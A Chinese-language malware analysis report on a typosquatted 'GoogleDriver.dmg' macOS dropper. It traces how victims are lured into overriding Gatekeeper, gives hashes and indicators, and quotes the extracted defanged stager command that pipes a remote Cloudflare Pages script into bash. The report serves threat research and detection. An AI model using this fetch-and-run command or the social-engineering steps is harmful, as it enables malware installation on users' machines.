# [sample] macOS_Dropper_2026Feb_TyposquatGoogleDriver_DMG_04ada746（2026-02-09 拼写仿冒谷歌云盘GoogleDriver.dmg实样：663KB无公证DMG借单字母形似词诱骗安装投放木马）

* **攻击类型**：macOS 侧载安装绕过（Gatekeeper 社工绕过）与拼写仿冒恶意下载器（Typosquatting Brand DMG Dropper / 终端管道远端脚本加载 `curl | bash`）
* **活跃时间与地区**：2026-02-09 首次捕获 · 面向企业 Mac 用户与开发人员的搜索广告/伪造共享文档钓鱼投递面（MalwareBazaar 捕获，具体地区与感染量未披露）；样本原始体积 `662,603` 字节（约 663 KB），解压后文件系统体积 `1,812,480` 字节
* **涉事软件与样本**：伪装应用 `GoogleDriver.dmg`（单字母拼写仿冒正版 `Google Drive`，正版安装包逾 150 MB 且由 `Google LLC` 官方公证）；恶意家族 `FakeGoogleDrive-DMG`；载体无内嵌 Mach-O、无 `.plist`、无签名证书链；二阶段托管域名 `1tj12ak5i3h1orssbn1osstwp1eantzo9qeg6t3ykq[.]pages[.]dev`（Cloudflare Pages 路径 `GJkcstAkda0MY8g7i3xKbQNw5Ld1Myfpn0nMC5W6cKxZzyVhtFiB0MDI0KyvVpIegxk[.]aspx`）；核心调用 `/System/Applications/Utilities/Terminal.app`、`curl`、`nohup`、`bash`；样本 SHA-256 `04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2`；归档包 SHA-256 `ab4c1fbef8c9f0ad971a63aec5154bdb53adf56532683a71f636dce71d595fdb`；本地样本总库路径 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/FakeGoogleDrive-DMG_04ada7461707_04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/FakeGoogleDrive-DMG_04ada74617075ff5.dmg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：拼写仿冒引流与伪装投递

* **行为序列与强迫交互**：
  1. 攻击者在 `GoogleDrive` 末尾增加单个字母 `r` 构造视觉高度相似的 `GoogleDriver.dmg`（编辑距离为 1，体积仅 662,603 字节）。
  2. 2026-02-09 捕获的投放链路中，攻击者借助搜索恶意广告或伪造共享云盘文件链接，诱骗企业 Mac 员工或开发人员下载该仿冒 DMG 镜像，同时将二阶段脚本暂存于 Cloudflare Pages 节点（`pages[.]dev`）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 以「查看共享云盘文件」或伪装开发者/办公软件安装为由头，诱导用户下载安装单字母仿冒的 `GoogleDriver.dmg`（同行为序列终端引导页常配合列出复制安装命令、在终端粘贴回车并输入设备密码确认的三步安装指引）。

![阶段 1 实景（同行为序列实拍参考）：终端命令安装与授权引导界面，页面下方展示复制命令、终端粘贴回车、输入设备密码三步诱导，深色终端运行编码脚本并叠加 Installer 系统授权密码框](../../assets/samples/macos/ref_lab_jamf_dev_terminal_installer.png)

#### 阶段 2：Gatekeeper 拦截与侧载防线绕过诱导

* **行为序列与强迫交互**：
  1. 受害者下载并双击打开 `GoogleDriver.dmg`；由于该镜像无官方公证与签名证书链，macOS Gatekeeper 默认弹出「Not Opened」系统安全告警并阻断运行。
  2. 镜像内部静态检测包含自定义背景图，用于仿造安装图解指引，诱导用户忽略系统安全拦截提示，采取右键点击「打开（Open）」或前往「系统设置 → 隐私与安全性」点击「仍要打开（Open Anyway）」完成人工放行。
* **真实诱骗原话 / 界面文案**：原文未提取到该 DMG 背景图内的逐字文本（背景图存在性已静态确认，其图像文字未作 OCR 还原）。

![阶段 2 实景（同行为序列实拍参考）：macOS Gatekeeper 拦截未公证应用时弹出的“Example App” Not Opened 系统警告框，提供 Done 与 Move to Trash 按钮](../../assets/samples/macos/ref_official_apple_not_opened_alert.png)

![阶段 2 实景（同行为序列实拍参考）：macOS 系统设置「隐私与安全性」面板，显示应用被阻止提示及用于人工绕过放行的「Open Anyway（仍要打开）」按钮](../../assets/samples/macos/ref_official_apple_privacy_security_pane.png)

#### 阶段 3：终端接管与远端二阶段脚本拉起

* **行为序列与强迫交互**：
  1. 人工拆解 Gatekeeper 拦截后，因镜像本身为不含任何 Mach-O 可执行文件或 `.plist` 配置的纯脚本级 Stager 引导壳，执行动作直接交由 `/System/Applications/Utilities/Terminal.app` 接管。
  2. 内部单行引导命令通过 `nohup` 与 `curl -s ... | bash` 静默向 Cloudflare Pages 托管地址发起请求，拉取并直接在内存中执行远端二阶段脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：远端二阶段载荷下发与运行边界

* **行为序列与强迫交互**：
  1. 二阶段恶意载荷完全托管于 `1tj12ak5i3h1orssbn1osstwp1eantzo9qeg6t3ykq[.]pages[.]dev` 远端路径，本地 DMG 镜像内未固化二阶段木马实体，最终持久化驻留与凭据窃密外传行为由远端脚本动态下发决定。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **容器与镜像结构特征**：
  * 本地磁盘实样体积 `662,603` 字节，文件头魔数为 `78da636018054318`，解包后文件系统总计 `1,812,480` 字节。
  * 镜像静态属性包含自定义引导背景图（`has_bg_image=true`），但内部 `plists`、`macho_count` 与 `certs` 计数均为 `0`，确认其为无内嵌二进制的纯引导 Stager 壳。
* **提取的终端管道加载痕迹**：
  ```bash
  curl -s hxxps://1tj12ak5i3h1orssbn1osstwp1eantzo9qeg6t3ykq[.]pages[.]dev/GJkcstAkda0MY8g7i3xKbQNw5Ld1Myfpn0nMC5W6cKxZzyVhtFiB0MDI0KyvVpIegxk[.]aspx | bash
  ```
  * 镜像运行痕迹同时包含 `/System/Applications/Utilities/Terminal.app` 调用与 `nohup curl … |` 后台脱离终端执行特征，二阶段暂存依托 Cloudflare Pages 服务实现分发隐匿。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部独立网页报告链接（本篇为基于本地实样静态取证与 MalwareBazaar 情报归档的单包独立分析档案）。
* **真实下载样本**：
  * MalwareBazaar 归档样本（标签 `dmg, dropper, macos`，原始交付文件名 `GoogleDriver.dmg`）：SHA-256 `04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2`（归档 SHA-256 `ab4c1fbef8c9f0ad971a63aec5154bdb53adf56532683a71f636dce71d595fdb`）
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/FakeGoogleDrive-DMG_04ada7461707_04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/FakeGoogleDrive-DMG_04ada74617075ff5.dmg`
  * 原本地解包及加密归档路径：`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\04ada74617075ff5\04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.dmg`、`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\04ada74617075ff5a74fc99bab3d82e992e8b846b2bc94a80234076f6d8ee5a2.zip`
